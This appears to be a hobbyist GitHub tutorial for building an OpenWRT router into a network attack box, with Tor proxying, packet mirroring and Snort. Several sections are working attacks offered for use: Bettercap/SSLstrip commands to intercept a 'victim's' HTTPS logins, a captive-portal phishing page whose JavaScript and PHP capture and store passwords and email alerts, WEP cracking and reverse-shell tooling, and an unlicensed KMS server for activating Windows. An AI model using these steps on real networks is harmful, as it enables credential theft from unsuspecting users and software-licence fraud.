I was looking for a wireless access point with some network functions for home.
I found this Chinese model at a good price in which OpenWRT and some security tools can be installed.

![](https://github.com/pollonegro/Lan-Dropbox/blob/master/img/1.png)

Go check if there is firmware for this device on the official site.

![](https://github.com/pollonegro/Lan-Dropbox/blob/master/img/2.png)

Look for the exact model

![](https://github.com/pollonegro/Lan-Dropbox/blob/master/img/3.png)

Download it

![](https://github.com/pollonegro/Lan-Dropbox/blob/master/img/4.png)

## 1 - INSTALL OPENWRT:

[Firmware for this device](http://archive.openwrt.org/chaos_calmer/15.05.1/ramips/mt7620/)

Fabric default interface:

![](https://github.com/pollonegro/Lan-Dropbox/blob/master/img/5.png)
![](https://github.com/pollonegro/Lan-Dropbox/blob/master/img/6.png)
![](https://github.com/pollonegro/Lan-Dropbox/blob/master/img/7.png)

New OpenWRT interface:
![](https://github.com/pollonegro/Lan-Dropbox/blob/master/img/9.png)

Set password and recommend changing the ip range by default 192.168.1.1 by 192.168.X.X so as not to cause conflict.

![Lan configuration](https://github.com/pollonegro/Lan-Dropbox/blob/master/img/lan1.png)
![Ip configuration](https://github.com/pollonegro/Lan-Dropbox/blob/master/img/lan2.png)

Activate ssh connection by lan, save and restart

![Ssh connection](https://github.com/pollonegro/Lan-Dropbox/blob/master/img/ssh.png)

### Connect by ssh to 192.168.X.X with user:
root // password_selected



### A - Copy the OpenWrt’s root filesystem onto an external USB flash drive:
```console
opkg update
opkg install block-mount
opkg install fdisk
```

### B - Activate USB support and ext4 file system
```console
opkg install kmod-usb-storage
opkg install kmod-fs-ext4
opkg install e2fsprogs
fdisk -l
```

### C - Delete partition and create a new one
```console
fdisk /dev/sda

root@OpenWrt:~# fdisk /dev/sda
Command (m for help): d
Selected partition 1
Partition 1 has been deleted.

Command (m for help): w
The partition table has been altered.
Calling ioctl() to re-read partition table.
Syncing disks.

Create the new partition, 
root@OpenWrt:~# fdisk /dev/sda

Welcome to fdisk (util-linux 2.25.2).
Changes will remain in memory only, until you decide to write them.
Be careful before using the write command.

Command (m for help): n
Partition type
 p primary (0 primary, 0 extended, 4 free)
 e extended (container for logical partitions)
Select (default p): p
Partition number (1-4, default 1): 
First sector (2048-61489151, default 2048): 
Last sector, +sectors or +size{K,M,G,T,P} (2048-61489151, default 61489151):

Created a new partition 1 of type 'Linux' and of size 29.3 GiB.

Command (m for help): w
The partition table has been altered.
Calling ioctl() to re-read partition table.
Syncing disks.
```

### D - Format the drive to ex4.
```console
mkfs.ext4 /dev/sda1
```

### E - Create a mount point and mount the partition you just created.
```console
mkdir /mnt/sda1
mount /dev/sda1 /mnt/sda1
```

### F - Copy the current file system to the USB stick partition.
```console
mkdir -p /tmp/cproot
mount --bind / /tmp/cproot
tar -C /tmp/cproot -cvf - . | tar -C /mnt/sda1 -xf -
umount /tmp/cproot
```

### G - Install nano
```console
opkg install nano
```
### H - Next use fstab to mount the USB drive when it boots up and use it as root
```console
block detect > /etc/config/fstab (create the initial /etc/config/fstab if not exist) or 
nano /etc/config/fstab
```
### I - Add the following to the text file.
```console
config 'mount'
 option target /
 option device /dev/sda1
 option fstype ext4
 option options rw,sync
 option enabled 1
 option enabled_fsck 0
```
### J - Reboot and test.

###  So far, ap with OpenWRT and 4GB of space for tools, captures ... and also add anonymity with tor.


## 2 - Tor proxy and anonymizing setup

### A - Login to the router via ssh, and take backup of all related configuration files, change the ssh IP according to your setup.
```console
ssh root@192.168.1.1
cp /etc/config/network  /etc/config/network.bac
cp /etc/config/dhcp     /etc/config/dhcp.bac
cp /etc/config/firewall /etc/config/firewall.bac
cp /etc/config/wireless /etc/config/wireless.bac
```
### B - Edit /etc/config/network and add a new network interface wifi
```console
config interface   'wifi'
    option proto   'static'
    option ipaddr  '192.168.2.1'
    option netmask '255.255.255.0'
```
### C - Edit /etc/config/dhcp and create new DHCP pool for the wifi interface
```console
config dhcp 'wifi'
    option interface    'wifi'
    option start        '100'    
    option limit        '150'    
    option leasetime    '12h' 
```
### D - Edit /etc/config/firewall and create a new firewall zone wifi and setup forwarding rules
```console
config zone
    option name    'wifi'
    option input   'ACCEPT'
    option output  'ACCEPT'
    option forward 'REJECT'
    option network 'wifi'

config forwarding
    option src     'wifi'
    option dest    'wan' 

config forwarding
    option src     'wan'
    option dest    'wifi'
```
### E - Edit /etc/config/wireless to modify the existing Wi-Fi hotspot setup, change the option network to wifi from lan in the wifi-iface section.
```console
config wifi-device    'radio0'
    option type       'mac80211'
    option hwmode     '11g'
    option path       'platform/ar933x_wmac'
    option htmode     'HT20'
    option channel    '1'
    option country    'IN'
    option txpower    '20'

config wifi-iface
    option device     'radio0'
    option ssid       'TorAP'
    option mode       'ap'
    option network    'wifi'
    option disabled   '0'
    option encryption 'psk2'
    option key        '2GardeniasParaTi'
```
### F - Bring up the wifi network interface and restart dnsmasq and network service.
```console
ifup wifi
/etc/init.d/dnsmasq  restart
/etc/init.d/network  restart
```
## OpenWrt tor setup

### G - Install Tor
```console
opkg update
opkg install tor
```
### H - I store the Tor related data in the /etc/tor/data folder instead of /var/lib/tor
```console
mkdir -p /etc/tor/data
```
### I - Backup 
```console
cp /etc/tor/torrc /etc/tor/torrc.bac
```
### J - Create a new Tor config file
```console
nano /etc/tor/torrc
```
### K - Configuration:
```console
DataDirectory /etc/tor/data/
Log notice file /etc/tor/data/notices.log

AllowUnverifiedNodes middle,rendezvous
VirtualAddrNetworkIPv4 10.192.0.0/11
AutomapHostsSuffixes .onion,.exit
AutomapHostsOnResolve 1

TransPort 9040
TransListenAddress 192.168.2.1

DNSPort 9053
DNSListenAddress 192.168.2.1

SocksPort 9050
SocksBindAddress 192.168.2.1:9050
SocksBindAddress 192.168.1.1:9050
```

### L - Tor start:
```console
/etc/init.d/tor start
```
### M - Monitor the Tor log data
```console
tail -f /etc/tor/data/notices.log (create first archive if dont exist)
```
edit Tor init script, `/etc/init.d/tor` to successfully start tor at every boot. I've to add some delay before starting the main tor process. Add sleep 30 before the procd_open_instance line close to the end of `/etc/init.d/tor` file.


## N - Firewall rules to forward all internet traffic through Tor network
Add iptables rules to forward all traffic from wlan0 interface through Tor network.

### O - Edit `/etc/firewall.user` file:
```console
tor_rules() {
iptables -t nat -A PREROUTING -i wlan0 -p tcp --dport 22 -j REDIRECT --to-ports 22
iptables -t nat -A PREROUTING -i wlan0 -p tcp --dport 9050 -j REDIRECT --to-ports 9050
iptables -t nat -A PREROUTING -i wlan0 -p udp --dport 53 -j REDIRECT --to-ports 9053
iptables -t nat -A PREROUTING -i wlan0 -p tcp --syn -j REDIRECT --to-ports 9040
}
tor_rules
```
### P - Restart the firewall service to take the changes effect.
```console
/etc/init.d/firewall restart
```
This rules wouldn't redirect ssh and SOCKS proxy requests from any device connected through WiFi .

### Q - Avoiding  issues due to low RAM
Adding a swap space will improve the scenario to a great extent, 8-16 MB of swap space is fine, it never consumes more than 2-3 MB of swap space.
To add swap space, it may used a dedicated swap partition or simply create a swap file and use it.
```console
dd if=/dev/zero of=/swap_file bs=1M count=32
mkswap /swap_file
echo 95 > /proc/sys/vm/swappiness
swapon /swap_file
```
### R - To make it permanent add vm.swappiness=95 to the `/etc/sysctl.conf` file.
```console
echo 'vm.swappiness=95' >>  /etc/sysctl.conf
```
Add swapon /swap_file to `/etc/rc.local` before the `exit 0` line, that's all. Here's how you can check memory usage after activating the swap.

## S - Test the OpenWrt Tor transparent proxy and auto forwarding
Connect a device to the new Wi-Fi hotspot, the connected device should receive a IP address in the 192.168.2.0/24 range. Check if Tor working or not, open up https://check.torproject.org/ in a browser to verify.

For check your public IP
```console
wget -cq http://ident.me -O -
```
In firefox proxy configuration is pretty simple, open Edit > Preferences > Advanced > Network > Connection > Settings from the menu bar. Then choose Manual proxy configuration set SOCKS host to 192.168.2.1 and Port 9050 and SOCKS v5 and must check the Remote DNS option. A screenshot bellow,
![](https://github.com/pollonegro/Lan-Dropbox/blob/master/img/ff_proxy_config.png)


# 3 - Analyzing with "Remote Wireshark Listener"

### A - SSH on the router with OpenWrt installed (port 22) and install `iptables-mod-tee` with the following command:
```console
opkg update
opkg install iptables-mod-tee
```
### B - Run the following iptables command to "redirect copy of each IP-packet (-s) from the interface (-o) to the ap-IP (-gateway)"
```console
iptables -A POSTROUTING -t mangle -o br-lan ! -s 192.168.9.121 -j TEE --gateway 192.168.9.183
```
### C - Run the following command to "redirect copy of each packet by-IP (-d) from the interface (-o) to ap-IP (-gateway)"
```console
iptables -A PREROUTING -t mangle -i br-lan ! -d 192.168.9.121 -j TEE --gateway 192.168.9.183
```
### D - Capture traffic in Wireshark with the following filter applied:
```console
(ip.src == 192.168.9.121) || (ip.dst == 192.168.9.121)
```
![](https://github.com/pollonegro/Lan-Dropbox/blob/master/img/wire.png)

## Capturing communication with tcpdump:
### E - SSH on the router and install "tcpdump" with the following command:
```console
opkg update
opkg install tcpdump
```
### F - Execute the following command to listen in the interface (-i) and save the information captured in a file (-w) and with details while doing it (-v).
```console
tcpdump -i any -v -w pcap.cap
```
Open the pcap.cap file with Wireshark for further analysis.

## Obtain HTTPS credentials with Bettercap and SSLstrip
### G - Installation of dependencies
```console
apt-get install build-essential ruby-dev libpcap-dev
```
### H - Clone the repository
```console
git clone https://github.com/evilsocket/bettercap
```
### I - Position ourselves in the project folder
```console
cd bettercap
```
### J - Build the gems.
```console
gem build bettercap.gemspec
```
### K - Install the gems
```console
gem install bettercap*.gem
```
### L - Open a terminal and write:
```console
bettercap
```
We should see all devices connected to our network, IP 192.168.100.251.
![](https://github.com/pollonegro/Lan-Dropbox/blob/master/img/better.png)

```console
bettercap -T [IP VÍCTIMA] --proxy -P POST
```
In my case it would be as follows: `bettercap -T 192.168.100.251 -proxy -P POST`

If we want the attack to be made to the entire network, we simply do not specify the IP of the victim, and it will start to capture all the network traffic.
```console
bettercap -T --proxy -P POST
```

Once the victim accesses any https page (in this case Facebook).
![](https://github.com/pollonegro/Lan-Dropbox/blob/master/img/face.png)

We can see the deciphered traffic, and therefore, the credentials in clear text.
![](https://github.com/pollonegro/Lan-Dropbox/blob/master/img/test1.png)


# 4 - Capacitive portal and additional Wifi interface
Install NoDogSplash through SSh

opkg upgrade
opkg install nodogsplash
uci set nodogsplash.@instance[0].enabled=1
uci commit
/etc/init.d/nodogsplash start
/etc/init.d/nodogsplash enable

Trough web interface go to:  Network > Wifi > Add

![Wifi interface](https://github.com/pollonegro/Lan-Dropbox/blob/master/img/wifi.png)
![Wifi config](https://github.com/pollonegro/Lan-Dropbox/blob/master/img/wifi2.png)

Finally Save & Apply and reboot

Edit `/etc/nodogsplash/htdocs/splash.html` (Main page of captive portal)

Check all with:   `ndsctl status`

Must return something similar to the following:

``````console
==================
NoDogSplash Status
====
Version: 0.9_beta9.9.9
Uptime: 0d 0h 0m 12s
Gateway Name: OpenWrt Nodogsplash
Managed interface: br-lan
Managed IP range: 0.0.0.0/0
Server listening: 192.168.13.1:2050
Splashpage: /etc/nodogsplash/htdocs/splash.html
Traffic control: no
Total download: 4 kByte; avg: 3.12533 kbit/s
Total upload: 8 kByte; avg: 5.822 kbit/s
====
Client authentications since start: 0
Current clients: 0
====
Blocked MAC addresses: none
Allowed MAC addresses: N/A
Trusted MAC addresses: none
========
``````

### A - Install PHP
Since the NoDogSplash server is not compatible with PHP, this allows me to use PHP with the default OpenWRT uHTTPd server without installing another independent web server. Installing PHP is easy through SSH with the command

```console
opkg install php5 php5-cgi
```
If this does not work, make sure you have the line `src/gz barrier_breaker_oldpackages http://downloads.openwrt.org/barrier_breaker/14.07/ar71xx/generic/packages/oldpackages/` in your `/etc/opkg.config` file and update the list of packages.

In `/etc/config/uhttpd`, add the interpreter of the line `list interpreter '.php=/usr/bin/php-cgi'` to the 'main' section.

### B - Set up the welcome page and capture the credentials
We want to create a specific presentation page for our target environment in an attempt to trick users into sending their credentials. We could also try to run malicious JavaScript or serve a malicious file such as an executable file, a browser extension or PDF.

To capture the credentials sent, I use the following code for the login form (snippet):
```console
<script type="text/javascript">
 function submitTextToCapture() {
      username = document.getElementById("username").value;
      password = document.getElementById("password").value;
      window.location = "http://192.168.0.1/capture.php?username=" + username + "&password=" + password;
    }
</script>
<form class="login-form">
 <input type="text" id="username" placeholder="username"/>
 <input type="password" id ="password" placeholder="password"/>
 <button type="button" id="button" onclick="submitTextToCapture()">Continue</button>
</form>

```
This presentation page is served from the NoDogSplash server (/etc/nodegsplash/htdocs/) using port 2050. After a user enters their credentials and sends them, window.location redirects the user to capture.php that is served from the default value of OpenWRT uHTTPd server (/www/) on port 80. Sending credentials to our capture.php page now gives us the ability to use PHP to perform the actions we want. As an example, I want to store the credentials in the router and send me an email to notify me once the credentials have been captured.

### C - To write to a local file I use the PHP fwrite function:
```console
$username = $_GET["username"];
$password = $_GET["password"];
$redir = "http://192.168.0.1/splash_error.html";
$file = fopen("stored.txt", "a");
fwrite($file, "Username: " . $username . "\n" . "Password: " . $password . "\n\n");
fclose($file);
```
### D - To send an alert by email, install msmtp on the router by executing the command:
```console
opkg install msmtp 
```
### E - Once installed, edit the configuration file /etc/msmtprc to include mail host information:
![](https://github.com/pollonegro/Lan-Dropbox/blob/master/img/mail.png)

The `php.ini` file must be edited to include the `sendmail_path = "/usr/bin/msmtp -C /etc/msmtprc` line.

The following code in `capture.php` to send an alert by email with certain information about the client and redirect them to a fake error page:

```console
$ip = $_SERVER['REMOTE_ADDR'];
$browser = $_SERVER['HTTP_USER_AGENT'];
$referrer = $_SERVER['HTTP_REFERER'];
```

The final result is an email alert and the credentials that are stored in a local file on the router:
![](https://github.com/pollonegro/Lan-Dropbox/blob/master/img/pas.png)

# 5 - KMS Server

### A - Install: (In OpenWRT shell)
```console

opkg install wget (if not installed)
opkg update

(Transferir archivos por SCP, desde consola linux):
scp luci-app-vlmcsd_1.0.2-1_all.ipk root@192.168.13.1:/tmp/
scp vlmcsd_svn1111-1_ramips_24kec.ipk root@192.168.13.1:/tmp/

(Por ssh en OpenWRT):
cd /tmp
opkg install vlmcsd_svn1111-1_ramips_24kec.ipk 
opkg install luci-app-vlmcsd_1.0.2-1_all.ipk 
opkg update

```
### B - Check if the automatic activation is configured correctly: (In windows client shell)
```console
nslookup -type=srv _vlmcs._tcp.lan
```
### C - Establish key management service: (In windows client shell)
```console
slmgr -skms 192.168.13.1
```
### D - Activate: (In windows client shell)
```console
slmgr -ato 
```

# 6 - SWORD Project (User Friendly Interface)
![](https://github.com/pollonegro/Lan-Dropbox/blob/master/img/sword.png)
```console
Pros:
User Friendly Interface
Speed
Runs on phone
Cons:
Limited Tools
Can’t launch Wi-Fi Attacks (while usb is used as storage)
```

```console
Extract these files /www directory
bash installed on your router otherwise the scripts wont work 
(opkg update; opkg install bash –force-depends)‏
give 655 to the /cgi-bin directory (chmod -R 655 /www/cgi-bin/*
navigate to  “192.168.13.1/SWORD” 
```
System Information:
![](https://github.com/pollonegro/Lan-Dropbox/blob/master/img/sword1.png)
Web Interface:
![](https://github.com/pollonegro/Lan-Dropbox/blob/master/img/sword2.png)
WEP Cracking:
![](https://github.com/pollonegro/Lan-Dropbox/blob/master/img/sword3.png)
Reverse Shell VPS:
![](https://github.com/pollonegro/Lan-Dropbox/blob/master/img/sword4.png)


# 6 - Snort
## Is a free and open source network intrusion prevention system (NIPS) and network intrusion detection system (NIDS)

### Install:

```console
opkg update #update repo
opkg install snort #install snort
vi /etc/config/snort #Choose interface and config file
vi /etc/snort/snort.conf #Setup snort config file
/etc/init.d/snort enable #Run snort @ startup
/etc/init.d/snort start #Start snort now
```

As of 03/03/2016 this will only install snort and run it without the installed config. In order to start with the config you must edit the /etc/init.d/snort file.


```console
procd_set_param command $PROG "-q" "--daq-dir" "/usr/lib/daq/" "-i" "$interface" "-s" "-N"
```

with

```console
procd_set_param command $PROG "-c" "$config_file" "-q" "--daq-dir" "/usr/lib/daq/" "-i" "$interface" "-s" "-N"
```

### Configuration:

```console
snort -c "snort.conf" -i "lo" --daq-dir /usr/lib/daq
```

### Start:
```console
/etc/init.d/snort start
```


```console

```

